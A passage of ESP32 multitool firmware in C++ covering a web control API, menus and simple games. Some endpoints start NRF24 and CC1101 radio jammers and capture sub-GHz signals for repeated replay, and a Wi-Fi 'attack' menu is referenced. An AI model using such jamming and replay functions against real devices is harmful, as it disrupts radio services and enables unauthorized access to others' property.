        markSettingsDirty();
        needsRedraw = true;
    } else if (action == "spectrum") {
        if (nrfJamActive) nrfJamStop();
        state = ST_NRF_SPECTRUM;
        needsRedraw = false;
    } else if (action == "sniffer") {
        if (nrfJamActive) nrfJamStop();
        nrfSnifferReset();
        nrfSnifferActive = true;
        state = ST_NRF_SNIFFER;
        needsRedraw = true;
    } else if (action == "nrfstart" && value >= 0 && value < NRF_JAM_MODE_COUNT) {
        ok = nrfJamStart((uint8_t)value);
        state = ok ? ST_NRF_JAM : ST_NRF_MENU;
        needsRedraw = true;
    } else if (action == "nrfstop") {
        nrfJamStop();
        state = ST_NRF_MENU;
        needsRedraw = true;
    } else if (action == "menu") {
        if (nrfJamActive) nrfJamStop();
        state = ST_MENU;
        needsRedraw = true;
    } else ok = false;

    server.send(ok ? 200 : 400, "application/json", ok ? "{\"ok\":true}" : "{\"ok\":false}");
}

void loadWebWifi() {
    if (LittleFS.exists(WEB_WIFI_FILE)) {
        File f = LittleFS.open(WEB_WIFI_FILE, "r");
        if (f) {
            webSsid = f.readStringUntil('\n'); webSsid.trim();
            webPassword = f.readStringUntil('\n'); webPassword.trim();
            f.close();
        }
    } else {
        // Переиспользуем уже сохранённый пароль WoL, если эта сеть там есть.
        for (int i = 0; i < wolNetworkCount; i++) {
            if (wolNetworks[i].ssid == webSsid) {
                webPassword = wolNetworks[i].pass;
                break;
            }
        }
    }
}

void connectWebWifi() {
    if (espnowReady) espnow_deinit();
    WiFi.persistent(false);
    WiFi.setSleep(false);
    // AP поднимаем ОДИН раз и больше не трогаем — иначе рвём клиентов.
    if (WiFi.getMode() != WIFI_AP_STA) {
        WiFi.mode(WIFI_AP_STA);
        if (!WiFi.softAP(WEB_AP_SSID, WEB_AP_PASSWORD, 1, false, 4)) {
            Serial.println(F("[WEB] softAP FAILED!"));
        }
    }
    IPAddress apIP = WiFi.softAPIP();
    Serial.printf("[WEB] AP: %s (ch1)\n", apIP.toString().c_str());
    if (webSsid.length() && WiFi.status() != WL_CONNECTED) {
        WiFi.begin(webSsid.c_str(), webPassword.c_str());
        Serial.printf("[WEB] STA connecting to '%s'...\n", webSsid.c_str());
    }
    webConnectStarted = millis();
    wifiActive = true;
}

void handleApiWifi() {
    String ssid = server.arg("ssid");
    if (!ssid.length()) { server.send(400, "application/json", "{\"ok\":false}"); return; }
    webSsid = ssid;
    webPassword = server.arg("pass");
    File f = LittleFS.open(WEB_WIFI_FILE, "w");
    if (f) { f.println(webSsid); f.println(webPassword); f.close(); }
    server.send(200, "application/json", "{\"ok\":true}");
    connectWebWifi();
}

void webStreamTick() {
    if (!webActive) return;
    WiFiClient inc = streamServer.accept();
    if (inc) {
        unsigned long t0 = millis();
        while (inc.connected() && !inc.available() && millis() - t0 < 10) delay(1);
        while (inc.available()) inc.read();
        inc.setNoDelay(true);
        inc.print(F("HTTP/1.1 200 OK\r\n"
                    "Content-Type: application/octet-stream\r\n"
                    "Access-Control-Allow-Origin: *\r\n"
                    "Cache-Control: no-store\r\n"
                    "Connection: close\r\n\r\n"));
        if (streamClient) streamClient.stop();
        streamClient = inc;
        streamHasLast = false;
        lastStreamPushMs = 0;
    }
    if (streamClient && streamClient.connected()) {
        unsigned long now = millis();
        if (now - lastStreamPushMs >= 33) {
            lastStreamPushMs = now;
            const uint8_t* buf = u8g2.getBufferPtr();
            if (!streamHasLast || memcmp(buf, streamLastBuf, 1024) != 0) {
                if (streamClient.write(buf, 1024) == 1024) {
                    memcpy(streamLastBuf, buf, 1024);
                    streamHasLast = true;
                } else {
                    streamClient.stop();
                    streamHasLast = false;
                }
            }
        }
    } else if (streamClient) {
        streamClient.stop();
        streamHasLast = false;
    }
}

void webTick() {
    if (!webActive) return;
    if (WiFi.status() == WL_CONNECTED) return;
    if (webSsid.length() == 0) return;
    if (millis() - webConnectStarted > 120000) {
        webConnectStarted = millis();
        // Только повторяем STA-подключение. AP НЕ пересоздаём,
        // иначе браузер отваливается каждые 30 секунд.
        WiFi.begin(webSsid.c_str(), webPassword.c_str());
        Serial.println(F("[WEB] STA retry..."));
    }
}

void startWebAP() {
    if (webActive) return;
    loadWebWifi();
    connectWebWifi();
    delay(200); // ждём поднятия AP
    server.on("/", handleRoot);
    server.on("/api/status", handleApiStatus);
    server.on("/api/screen", handleApiScreen);
    server.on("/api/spectrum", handleApiSpectrum);
    server.on("/api/key", handleApiKey);
    server.on("/api/action", handleApiAction);
    server.on("/api/wifi", HTTP_POST, handleApiWifi);
    server.on("/files", handleFilesPage);
    server.on("/view", handleViewFile);
    server.on("/save", HTTP_POST, handleSaveFile);
    server.on("/delete", handleDeleteFile);
    server.on("/download", handleDownload);
    server.on("/upload", HTTP_POST, handleUploadDone, handleUpload);
    server.on("/passwords", handlePasswordsPage);
    server.on("/addpassword", HTTP_POST, handleAddPassword);
    server.on("/deletepassword", handleDeletePassword);
    server.on("/pet", handlePetPage);
    server.on("/petaction", handlePetAction);
    server.on("/wol", handleWolPage);
    server.on("/wol/add", HTTP_POST, handleWolAdd);
    server.on("/wol/del", handleWolDel);
    // IR API
    server.on("/api/ir/brands", []() {
        String json = "{\"cats\":[";
        for (int c = 0; c < irGetCatCount(); c++) {
            if (c) json += ",";
            json += "\"" + String(irGetCatName(c)) + "\"";
        }
        json += "],\"brands\":[";
        for (int i = 0; i < irGetBrandCount(); i++) {
            if (i) json += ",";
            uint8_t cat = irGetBrandCat(i);
            json += "{\"name\":\"" + String(irGetBrandName(i)) + "\"";
            json += ",\"cat\":" + String(cat);
            json += ",\"catName\":\"" + String(irGetCatName(cat)) + "\"";
            json += ",\"codes\":[";
            for (int j = 0; j < irGetCodeCount(i); j++) {
                if (j) json += ",";
                json += "{\"name\":\"" + String(irGetCodeName(i, j)) + "\"}";
            }
            json += "]}";
        }
        json += "]}";
        server.sendHeader("Cache-Control", "no-store");
        server.send(200, "application/json", json);
    });
    server.on("/api/ir/send", HTTP_POST, []() {
        int b = server.arg("brand").toInt();
        int c = server.arg("code").toInt();
        if (b >= 0 && b < irGetBrandCount() && c >= 0 && c < irGetCodeCount(b)) {
            irSendTV(b, c);
            server.send(200, "application/json", "{\"ok\":true}");
        } else {
            server.send(400, "application/json", "{\"ok\":false}");
        }
    });
    // CC1101 API
    server.on("/api/cc1101/status", []() {
        String json = "{";
        json += "\"freq\":" + String(ccFreq, 3);
        json += ",\"mode\":" + String(ccMode);
        json += ",\"power\":" + String(ccPower);
        json += ",\"mod\":" + String(ccModulation);
        json += ",\"bw\":" + String(ccBw);
        json += ",\"dr\":" + String(ccDr);
        json += ",\"rx\":" + String(ccRxCount);
        json += ",\"tx\":" + String(ccTxCount);
        json += ",\"jam\":" + String(ccJamCount);
        json += ",\"cap\":" + String(ccCaptureCount);
        json += "}";
        server.sendHeader("Cache-Control", "no-store");
        server.send(200, "application/json", json);
    });
    server.on("/api/cc1101/freq", HTTP_POST, []() {
        float f = server.arg("freq").toFloat();
        ccSetFreq(f);
        server.send(200, "application/json", "{\"ok\":true,\"freq\":" + String(ccFreq, 3) + "}");
    });
    server.on("/api/cc1101/power", HTTP_POST, []() {
        int p = server.arg("power").toInt();
        ccSetPower(p);
        server.send(200, "application/json", "{\"ok\":true,\"power\":" + String(ccPower) + "}");
    });
    server.on("/api/cc1101/mode", HTTP_POST, []() {
        String m = server.arg("mode");
        if (m == "rx") {
            ccStartRX();
        } else if (m == "jam") {
            ccJammerStart();
        } else if (m == "stop") {
            if (ccMode == CC_JAMMER) ccJammerStop();
            else { ccStrobe(0x36); ccMode = CC_IDLE; }
        } else if (m == "spec_reset") {
            ccSpectrumReset();
        } else if (m == "clear") {
            ccCaptureCount = 0;
            ccSaveCapturesJson();
        } else if (m == "0" || m == "1" || m == "3" || m == "4" || m == "7") {
            ccSetModulation((uint8_t)m.toInt());
        } else {
            server.send(400, "application/json", "{\"ok\":false}");
            return;
        }
        server.send(200, "application/json", "{\"ok\":true,\"mode\":" + String(ccMode) + "}");
    });
    server.on("/api/cc1101/spectrum", []() {
        if (ccMode != CC_JAMMER && ccMode != CC_TX) ccSpectrumSweep(true);
        server.setContentLength(CC_SPEC_POINTS);
        server.sendHeader("Cache-Control", "no-store");
        server.send(200, "application/octet-stream", "");
        server.client().write(ccSpectrum, CC_SPEC_POINTS);
    });
    server.on("/api/cc1101/captures", []() {
        if (ccCapturesDirty) ccSaveCapturesJson();
        String json = "{\"captures\":[";
        for (int i = 0; i < min(ccCaptureCount, CC_CAPTURE_MAX); i++) {
            if (i) json += ",";
            CapturedPkt* p = &ccCaptures[i];
            String nm = String(p->name[0] ? p->name : "Signal");
            nm.replace("\\", "\\\\");
            nm.replace("\"", "\\\"");
            json += "{";
            json += "\"name\":\"" + nm + "\"";
            json += ",\"freq\":" + String(p->freq, 6);
            json += ",\"len\":" + String(p->len);
            json += ",\"rssi\":" + String(p->rssi);
            json += ",\"lqi\":" + String(p->lqi);
            json += ",\"time\":" + String(p->timestamp);
            json += "}";
        }
        json += "]}";
        server.sendHeader("Cache-Control", "no-store");
        server.send(200, "application/json", json);
    });
    server.on("/api/cc1101/capture_rename", HTTP_POST, []() {
        int idx = server.arg("idx").toInt();
        String nm = server.arg("name");
        nm.trim();
        if (idx >= 0 && idx < min(ccCaptureCount, CC_CAPTURE_MAX) && nm.length() > 0) {
            strncpy(ccCaptures[idx].name, nm.c_str(), sizeof(ccCaptures[idx].name) - 1);
            ccCaptures[idx].name[sizeof(ccCaptures[idx].name) - 1] = 0;
            ccSaveCapturesJson();
            server.send(200, "application/json", "{\"ok\":true}");
        } else {
            server.send(400, "application/json", "{\"ok\":false}");
        }
    });
    server.on("/api/cc1101/capture_delete", HTTP_POST, []() {
        int idx = server.arg("idx").toInt();
        if (ccDeleteCapture(idx)) {
            server.send(200, "application/json", "{\"ok\":true}");
        } else {
            server.send(400, "application/json", "{\"ok\":false}");
        }
    });
    server.on("/api/cc1101/replay", HTTP_POST, []() {
        int idx = server.arg("idx").toInt();
        int rep = server.arg("repeat").toInt();
        if (rep <= 0) rep = 1;
        if (idx == -1 && ccCaptureCount > 0) {
            ccReplayAll(rep, 100);
            server.send(200, "application/json", "{\"ok\":true}");
        } else if (idx >= 0 && idx < ccCaptureCount) {
            CapturedPkt* p = &ccCaptures[idx];
            for (int r = 0; r < rep; r++) {
                ccSetFreq(p->freq);
                ccSendRaw(p->data, p->len);
                if (r + 1 < rep) delay(80);
            }
            server.send(200, "application/json", "{\"ok\":true}");
        } else {
            server.send(400, "application/json", "{\"ok\":false}");
        }
    });
    server.onNotFound([]() { server.send(404, "text/plain; charset=utf-8", "Not found"); });
    server.begin();
    streamServer.begin();
    streamServer.setNoDelay(true);
    streamHasLast = false;
    webActive = true;
}
void stopWebAP() {
    webActive = false;
    if (streamClient) streamClient.stop();
    streamServer.stop();
    streamHasLast = false;
    server.stop();
    WiFi.softAPdisconnect(true);
    wifiDown();
}

// ==================== МЕНЮ ====================
void drawScrollMenu(const char* const* items, int count, int selected,
                    int pageSize, int yStart, int lineHeight, int xText, int xCursor) {
    int top = 0;
    if (selected >= pageSize) top = selected - pageSize + 1;
    if (top + pageSize > count) top = max(0, count - pageSize);
    u8g2.setFont(u8g2_font_10x20_t_cyrillic);
    for (int i = 0; i < pageSize; i++) {
        int idx = top + i; if (idx >= count) break;
        int y = yStart + (i * lineHeight);
        if (idx == selected) { u8g2.setCursor(xCursor, y); u8g2.print(">"); }
        u8g2.setCursor(xText, y);
        char buf[24];
        strncpy(buf, items[idx], sizeof(buf) - 1);
        buf[sizeof(buf) - 1] = 0;
        u8g2.print(buf);
    }
    u8g2.setFont(u8g2_font_5x8_t_cyrillic);
    if (top > 0) { u8g2.setCursor(120, 8); u8g2.print("^"); }
    if (top + pageSize < count) { u8g2.setCursor(120, 64); u8g2.print("v"); }
}



void buildGridLayout() {
    grid.itemCount = totalMenuItems;
    grid.cols = 7;
    grid.rows = (grid.itemCount + grid.cols - 1) / grid.cols;
    grid.cellW = 128 / grid.cols;
    grid.cellH = 64 / 4;
    grid.visibleRows = 4;
    grid.iconBox = min(grid.cellW, grid.cellH) - 6;
    if (grid.iconBox < 10) grid.iconBox = 10;
    if (grid.iconBox > 20) grid.iconBox = 20;
    grid.labelSize = 1;
    if (grid.rows <= grid.visibleRows) {
        grid.scroll = 0;
    } else {
        int selRow = menuIndex / grid.cols;
        if (selRow < grid.scroll) grid.scroll = selRow;
        if (selRow >= grid.scroll + grid.visibleRows) grid.scroll = selRow - grid.visibleRows + 1;
    }
    grid.x = 0;
    grid.y = 0;
    grid.redrawAll = true;
}

void drawGridCell(int idx, int col, int row, bool selected) {
    int cx = grid.x + col * grid.cellW + grid.cellW / 2;
    int cy = grid.y + row * grid.cellH + grid.cellH / 2 - 2;
    uint16_t color = selected ? 0 : 1;
    uint16_t bg = selected ? 1 : 0;
    u8g2.setDrawColor(color);
    if (selected) {
        u8g2.drawBox(grid.x + col * grid.cellW + 2, grid.y + row * grid.cellH + 2, grid.cellW - 4, grid.cellH - 4);
    }
    if (idx < totalMenuItems && menuItems[idx]) {
        menuItems[idx]->drawIcon(cx, cy - 4, grid.iconBox, color, bg);
    }
    u8g2.setDrawColor(color);
    u8g2.setFont(u8g2_font_5x8_t_cyrillic);
    String name = menuItems[idx]->getName();
    int textW = name.length() * 5;
    int tx = cx - textW / 2;
    int ty = cy + grid.iconBox / 2 + 8;
    if (tx < grid.x + col * grid.cellW + 2) tx = grid.x + col * grid.cellW + 2;
    if (tx + textW > grid.x + (col + 1) * grid.cellW - 2) tx = grid.x + (col + 1) * grid.cellW - 2 - textW;
    u8g2.setCursor(tx, ty);
    u8g2.print(name);
}

void drawGridScrollBar() {
    if (grid.rows <= grid.visibleRows) return;
    int sbX = 126;
    int sbY = grid.y + 2;
    int sbH = grid.visibleRows * grid.cellH - 4;
    int sbW = 2;
    u8g2.setDrawColor(1);
    u8g2.drawFrame(sbX, sbY, sbW, sbH);
    float thumbH = (float)grid.visibleRows / grid.rows * sbH;
    float thumbY = (float)grid.scroll / (grid.rows - grid.visibleRows) * (sbH - thumbH);
    u8g2.drawBox(sbX, sbY + (int)thumbY, sbW, (int)thumbH + 1);
}

bool menuAnimStep() {
    return advanceMenuAnimation(mainMenuAnimation, menuIndex, totalMenuItems);
}

void drawCenteredMenuText(const String& text, const uint8_t* font, int baseline) {
    u8g2.setFont(font);
    int textWidth = u8g2.getUTF8Width(text.c_str());
    if (textWidth > 128) {
        u8g2.setFont(u8g2_font_9x15_t_cyrillic);
        textWidth = u8g2.getUTF8Width(text.c_str());
    }
    if (textWidth > 128) {
        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        textWidth = u8g2.getUTF8Width(text.c_str());
    }
    if (textWidth > 128) {
        u8g2.setFont(u8g2_font_5x8_t_cyrillic);
        textWidth = u8g2.getUTF8Width(text.c_str());
    }
    u8g2.setCursor(max(0, (128 - textWidth) / 2), baseline);
    u8g2.print(text);
}

void drawVerticalMenu() {
    u8g2.firstPage();
    do {
        u8g2.setDrawColor(1);
        if (totalMenuItems <= 0) {
            drawCenteredMenuText(String("Нет инструментов"), u8g2_font_9x15_t_cyrillic, 36);
        } else {
            menuIndex = constrain(menuIndex, 0, totalMenuItems - 1);
            int base = (int)floorf(mainMenuAnimation.position);
            for (int item = base - 1; item <= base + 1; item++) {
                int idx = ((item % totalMenuItems) + totalMenuItems) % totalMenuItems;
                if (!menuItems[idx]) continue;
                float relativePosition = (float)item - mainMenuAnimation.position;
                int centerY = 32 + (int)lroundf(relativePosition * 22.0f);
                if (centerY < -8 || centerY > 72) continue;
                bool selected = idx == menuIndex;
                drawCenteredMenuText(
                    menuItems[idx]->getName(),
                    selected ? u8g2_font_10x20_t_cyrillic : u8g2_font_9x15_t_cyrillic,
                    centerY + (selected ? 9 : 6));
            }
        }
    } while (u8g2.nextPage());
}



// ==================== ЕДИНОЕ МЕНЮ ПОДРАЗДЕЛОВ ====================
void drawMenuPageWithIndex(HorizontalMenuState& menu, const char* const* items,
                           int count, int* selectedIdx, const char* title) {
    if (count <= 0) return;
    menu.selectedIndex = constrain(menu.selectedIndex, 0, count - 1);
    drawToolSubMenuPage(title, items, count, menu.selectedIndex, menu);
    if (selectedIdx) *selectedIdx = menu.selectedIndex;
}

void updateActiveToolMenuAnimation() {
    bool animating = false;
    switch (state) {
        case ST_WIFI_MENU:
            animating = advanceMenuAnimation(menuWifi, menuWifi.selectedIndex, wifiMenuCount);
            break;
        case ST_WIFI_LIST:
            menuWifiNetworks.selectedIndex = wifiListSelect;
            animating = advanceMenuAnimation(menuWifiNetworks, wifiListSelect, wifiListCount);
            break;
        case ST_WIFI_ACTION:
            animating = advanceMenuAnimation(menuAttack, attackMenuIdx, attackMenuCount);
            break;
        case ST_READER_LIST:
            animating = advanceMenuAnimation(menuReader, bookIndex, bookCount);
            break;
        case ST_PASSWORD_LIST:
            animating = advanceMenuAnimation(menuVault, vaultIndex, vaultCount);
            break;
        case ST_GAMES_MENU:
            animating = advanceMenuAnimation(menuGames, monView, 5);
            break;
        case ST_MACRO_LIST:
            if (!macroSending) animating = advanceMenuAnimation(menuMacro, macroIndex, macroCount);
            break;
        case ST_VISUAL_MENU:
            animating = advanceMenuAnimation(menuVisual, (int)visualType, visualCount);
            break;
        case ST_WOL_NETWORKS:
            animating = advanceMenuAnimation(menuWolNetworks, wolNetworkIdx, wolNetworkCount);
            break;
        case ST_WOL_MENU:
            animating = advanceMenuAnimation(menuWol, wolMenuIdx, wolMenuCount);
            break;
        case ST_WOL_DEVICES:
            animating = advanceMenuAnimation(menuWolDevices, wolDeviceIdx, wolDeviceCount);
            break;
        case ST_WOL_SAVED:
            animating = advanceMenuAnimation(menuWolSaved, wolSavedIdx, wolSavedCount);
            break;
        case ST_NRF_MENU:
            animating = advanceMenuAnimation(menuNrf, nrfMenuIdx, nrfSubMenuCount);
            break;
        case ST_IR_MENU:
            animating = advanceMenuAnimation(menuIrCats, irCatIdx, irGetCatCount());
            break;
        case ST_IR_BRAND:
            animating = advanceMenuAnimation(menuIr, irBrandPos, irGetBrandCountInCat(irCatIdx));
            break;
        case ST_IR_CODE:
            menuIrCodes.selectedIndex = irCodeMenuIdx;
            animating = advanceMenuAnimation(menuIrCodes, irCodeMenuIdx, irGetCodeCount(irBrandIdx));
            break;
        case ST_CC1101_MENU:
            animating = advanceMenuAnimation(menuCc1101, menuCc1101.selectedIndex, 5);
            break;
        case ST_SETTINGS:
            animating = advanceMenuAnimation(menuSettings, settingsParam, 3);
            break;
        default:
            break;
    }
    if (animating) needsRedraw = true;
}

void drawPageMenu() {
    if (!gridMode) {
        drawVerticalMenu();
        return;
    }
    {
        if (grid.redrawAll || grid.lastIndex != menuIndex) {
            buildGridLayout();
            grid.lastIndex = menuIndex;
            grid.redrawAll = false;
        }
        u8g2.firstPage();
        do {
            int startIdx = grid.scroll * grid.cols;
            int endIdx = min(startIdx + grid.visibleRows * grid.cols, totalMenuItems);
            for (int idx = startIdx; idx < endIdx; idx++) {
                int relIdx = idx - startIdx;
                int col = relIdx % grid.cols;
                int row = relIdx / grid.cols;
                bool selected = (idx == menuIndex);
                drawGridCell(idx, col, row, selected);
            }
            drawGridScrollBar();
            u8g2.setFont(u8g2_font_5x8_t_cyrillic);
            u8g2.setCursor(2, 63);
            u8g2.print("\x10\x11\x12\x13 Enter Back");
        } while (u8g2.nextPage());
    }
}



void drawWolNetworks();
void drawWolMenu();
void drawWolConnecting();
void drawWolScan();
void drawWolDevices();
void drawWolSaved();

// ---------- ИГРЫ ----------
void snakeInit() {
    snakeLen = 3; snakeDir = 0;
    snakeX[0]=10; snakeY[0]=5; snakeX[1]=9; snakeY[1]=5; snakeX[2]=8; snakeY[2]=5;
    foodX = random(1, SNAKE_W-1); foodY = random(0, SNAKE_H);
    snakeScore = 0; snakeSpeed = 300; snakeGameOver = false;
    lastSnakeMove = millis();
}
void snakeUpdate(unsigned long now) {
    if (snakeGameOver) return;
    if (now - lastSnakeMove < (unsigned long)snakeSpeed) return;
    lastSnakeMove = now;
    int hx = snakeX[0], hy = snakeY[0];
    if (snakeDir == 0) hx++; else if (snakeDir == 1) hy++;
    else if (snakeDir == 2) hx--; else hy--;
    if (hx < 0 || hx >= SNAKE_W || hy < 0 || hy >= SNAKE_H) {
        snakeGameOver = true;
        if (snakeScore > snakeBest) { snakeBest = snakeScore; saveScores(); }
        return;
    }
    for (int i = 0; i < snakeLen; i++)
        if (snakeX[i] == hx && snakeY[i] == hy) {
            snakeGameOver = true;
            if (snakeScore > snakeBest) { snakeBest = snakeScore; saveScores(); }
            return;
        }
    for (int i = snakeLen - 1; i > 0; i--) { snakeX[i] = snakeX[i-1]; snakeY[i] = snakeY[i-1]; }
    snakeX[0] = hx; snakeY[0] = hy;
    if (hx == foodX && hy == foodY) {
        snakeScore++;
        if (snakeLen < SNAKE_W * SNAKE_H) snakeLen++;
        foodX = random(0, SNAKE_W); foodY = random(0, SNAKE_H);
        if (snakeSpeed > 100) snakeSpeed -= 12;
    }
}
void drawSnake() {
    u8g2.firstPage();
    do {
        u8g2.drawBox(foodX*SNAKE_CELL, foodY*SNAKE_CELL, SNAKE_CELL-1, SNAKE_CELL-1);
        for (int i = 0; i < snakeLen; i++) {
            if (i == 0) u8g2.drawBox(snakeX[i]*SNAKE_CELL, snakeY[i]*SNAKE_CELL, SNAKE_CELL-1, SNAKE_CELL-1);
            else u8g2.drawFrame(snakeX[i]*SNAKE_CELL, snakeY[i]*SNAKE_CELL, SNAKE_CELL-1, SNAKE_CELL-1);
        }
        u8g2.setFont(u8g2_font_5x8_t_cyrillic);
        u8g2.setCursor(0, 63); u8g2.print(snakeScore);
        u8g2.setCursor(100, 63); u8g2.print("best "); u8g2.print(snakeBest);
        if (snakeGameOver) {
            u8g2.drawBox(28, 22, 72, 18); u8g2.setDrawColor(0);
            u8g2.setFont(u8g2_font_9x15_t_cyrillic);
            u8g2.setCursor(32, 36); u8g2.print("GAME OVER");
            u8g2.setDrawColor(1);
        }
    } while (u8g2.nextPage());
}
void reactionInit() { reactRound = 0; reactSum = 0; reactState = 0; }
void reactionStartRound() {
    reactRound++;
    if (reactRound > 5) {
        reactState = 3;
        unsigned long avg = reactSum / 5;
        if (reactBest == 0 || avg < reactBest) { reactBest = avg; saveScores(); }
        return;
    }
    reactTarget = random(0, 4);
    reactState = 1;
    reactWaitUntil = millis() + random(1000, 3000);
}
void drawReaction() {
    u8g2.firstPage();
    do {
        if (reactState == 0) {
            u8g2.setFont(u8g2_font_9x15_t_cyrillic);
            u8g2.setCursor(15, 30); u8g2.print("Реакция");
            u8g2.setFont(u8g2_font_6x12_t_cyrillic);
            u8g2.setCursor(20, 50); u8g2.print("Enter - старт");
            if (reactBest > 0) { u8g2.setCursor(20, 62); u8g2.print("Рекорд: "); u8g2.print(reactBest); u8g2.print("мс"); }
        } else if (reactState == 1) {
            u8g2.setFont(u8g2_font_10x20_t_cyrillic);
            u8g2.setCursor(30, 40); u8g2.print("...");
            u8g2.setFont(u8g2_font_6x12_t_cyrillic);
            u8g2.setCursor(30, 60); u8g2.print("Раунд "); u8g2.print(reactRound); u8g2.print("/5");
        } else if (reactState == 2) {
            const char* s[] = {"^", "v", "<", ">"};
            u8g2.setFont(u8g2_font_10x20_t_cyrillic);
            u8g2.setCursor(55, 40); u8g2.print(s[reactTarget]);
            u8g2.setFont(u8g2_font_6x12_t_cyrillic);
            u8g2.setCursor(30, 60); u8g2.print("Раунд "); u8g2.print(reactRound); u8g2.print("/5");
        } else if (reactState == 3) {
            u8g2.setFont(u8g2_font_9x15_t_cyrillic);
            u8g2.setCursor(15, 20); u8g2.print("Готово!");
            u8g2.setFont(u8g2_font_6x12_t_cyrillic);
            u8g2.setCursor(15, 40); u8g2.print("Среднее: "); u8g2.print(reactSum/5); u8g2.print(" мс");
            u8g2.setCursor(15, 54); u8g2.print("Рекорд: "); u8g2.print(reactBest); u8g2.print(" мс");
            u8g2.setCursor(15, 64); u8g2.print("Enter - снова");
        }
    } while (u8g2.nextPage());
}
void diceInit() { diceValue = 1; diceDisplay = 1; diceRolling = false; }
void drawDice() {
    u8g2.firstPage();
    do {
        u8g2.setFont(u8g2_font_10x20_t_cyrillic);
        u8g2.setCursor(35, 25); u8g2.print("Кубик");
        u8g2.setCursor(55, 55); u8g2.print(diceDisplay);
        if (!diceRolling) {
            u8g2.setFont(u8g2_font_6x12_t_cyrillic);
            u8g2.setCursor(20, 64); u8g2.print("Enter - бросок");
        }
    } while (u8g2.nextPage());
}
void flapyInit() {
    flapyBirdY = 25.0f; flapyBirdV = 0.0f; flapyScore = 0;
    flapyGameOver = false; flapyStarted = false; flapySpeed = 1.5f;
    for (int i = 0; i < FLAPY_PIPE_COUNT; i++) {
        flapyPipes[i] = 128 + i * 50;
        flapyGapY[i] = random(8, FLAPY_GROUND - FLAPY_GAP - 5);
    }
    flapyLastFrame = millis();
}
void flapyJump() { flapyBirdV = FLAPY_JUMP; }
void flapyUpdate(unsigned long now) {
    if (flapyGameOver || !flapyStarted) return;
    if (now - flapyLastFrame < 20) return;
    flapyLastFrame = now;
    flapyBirdV += FLAPY_GRAVITY;
    flapyBirdY += flapyBirdV;
    if (flapyBirdY < 0) { flapyBirdY = 0; flapyBirdV = 0; }
    if (flapyBirdY + FLAPY_BIRD_H >= FLAPY_GROUND) {
        flapyBirdY = FLAPY_GROUND - FLAPY_BIRD_H;
        flapyGameOver = true;
        if (flapyScore > flapyBest) { flapyBest = flapyScore; saveScores(); }
        return;
    }
    for (int i = 0; i < FLAPY_PIPE_COUNT; i++) {
        flapyPipes[i] -= flapySpeed;
        if (flapyPipes[i] + FLAPY_PIPE_W < 0) {
            int maxX = 0;
            for (int j = 0; j < FLAPY_PIPE_COUNT; j++)
                if (flapyPipes[j] > maxX) maxX = flapyPipes[j];
            flapyPipes[i] = maxX + 50;
            flapyGapY[i] = random(8, FLAPY_GROUND - FLAPY_GAP - 5);
            flapyScore++;
            if (flapySpeed < 4.0f) flapySpeed += 0.08f;
        }
        int br = FLAPY_BIRD_X + FLAPY_BIRD_W;
        int bb = (int)flapyBirdY + FLAPY_BIRD_H;
        int bt = (int)flapyBirdY;
        if (br > flapyPipes[i] && FLAPY_BIRD_X < flapyPipes[i] + FLAPY_PIPE_W) {
            if (bt < flapyGapY[i] || bb > flapyGapY[i] + FLAPY_GAP) {
                flapyGameOver = true;
                if (flapyScore > flapyBest) { flapyBest = flapyScore; saveScores(); }
                return;
            }
        }
    }
}
void drawFlappy() {
    u8g2.firstPage();
    do {
        u8g2.drawLine(0, FLAPY_GROUND, 127, FLAPY_GROUND);
        u8g2.drawLine(0, FLAPY_GROUND+1, 127, FLAPY_GROUND+1);
        for (int i = 0; i < FLAPY_PIPE_COUNT; i++) {
            int x = flapyPipes[i];
            if (x < -FLAPY_PIPE_W || x > 127) continue;
            u8g2.drawBox(x, 0, FLAPY_PIPE_W, flapyGapY[i]);
            u8g2.drawBox(x, flapyGapY[i]+FLAPY_GAP, FLAPY_PIPE_W, FLAPY_GROUND-(flapyGapY[i]+FLAPY_GAP));
        }
        u8g2.drawBox(FLAPY_BIRD_X, (int)flapyBirdY, FLAPY_BIRD_W, FLAPY_BIRD_H);
        u8g2.drawPixel(FLAPY_BIRD_X + FLAPY_BIRD_W, (int)flapyBirdY + 2);
        u8g2.drawPixel(FLAPY_BIRD_X + FLAPY_BIRD_W, (int)flapyBirdY + 3);
        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        u8g2.setCursor(2, 12); u8g2.print(flapyScore);
        if (!flapyStarted) {
            u8g2.drawBox(18, 22, 92, 22); u8g2.setDrawColor(0);
            u8g2.setFont(u8g2_font_6x12_t_cyrillic);
            u8g2.setCursor(24, 32); u8g2.print("Enter — старт");
            u8g2.setCursor(24, 42); u8g2.print("Jump: Enter/Up");
            u8g2.setDrawColor(1);
        }
        if (flapyGameOver) {
            u8g2.drawBox(20, 20, 88, 26); u8g2.setDrawColor(0);
            u8g2.setFont(u8g2_font_9x15_t_cyrillic);
            u8g2.setCursor(26, 32); u8g2.print("GAME OVER");
            u8g2.setFont(u8g2_font_6x12_t_cyrillic);
            u8g2.setCursor(26, 44); u8g2.print("Enter - снова");
            u8g2.setDrawColor(1);
        }
    } while (u8g2.nextPage());
}
void drawPetSprite(int x, int y, uint8_t hunger, uint8_t happy, bool sleeping) {
    u8g2.drawDisc(x + 16, y + 22, 10, U8G2_DRAW_ALL);
    u8g2.drawTriangle(x + 8, y + 14, x + 12, y + 6, x + 16, y + 12);
    u8g2.drawTriangle(x + 24, y + 12, x + 28, y + 6, x + 32, y + 14);
    u8g2.setDrawColor(0);
    if (sleeping) {
        u8g2.drawLine(x + 11, y + 20, x + 15, y + 20);
        u8g2.drawLine(x + 21, y + 20, x + 25, y + 20);
    } else {
        u8g2.drawDisc(x + 13, y + 20, 2, U8G2_DRAW_ALL);
        u8g2.drawDisc(x + 23, y + 20, 2, U8G2_DRAW_ALL);
    }
    u8g2.setDrawColor(1);
    int mood = (happy > 60) ? 2 : (happy < 30) ? 0 : 1;
    if (sleeping) u8g2.drawCircle(x + 18, y + 26, 1, U8G2_DRAW_ALL);
    else if (mood == 2) {
        u8g2.drawPixel(x + 16, y + 27); u8g2.drawPixel(x + 17, y + 28);
        u8g2.drawPixel(x + 18, y + 28); u8g2.drawPixel(x + 19, y + 27);
    } else if (mood == 0) {
        u8g2.drawPixel(x + 16, y + 28); u8g2.drawPixel(x + 17, y + 27);
        u8g2.drawPixel(x + 18, y + 27); u8g2.drawPixel(x + 19, y + 28);
    } else {
        u8g2.drawLine(x + 16, y + 27, x + 20, y + 27);
    }
    if (hunger < 30 && !sleeping) u8g2.drawDisc(x + 13, y + 24, 1, U8G2_DRAW_ALL);
}
void drawTamagotchi() {
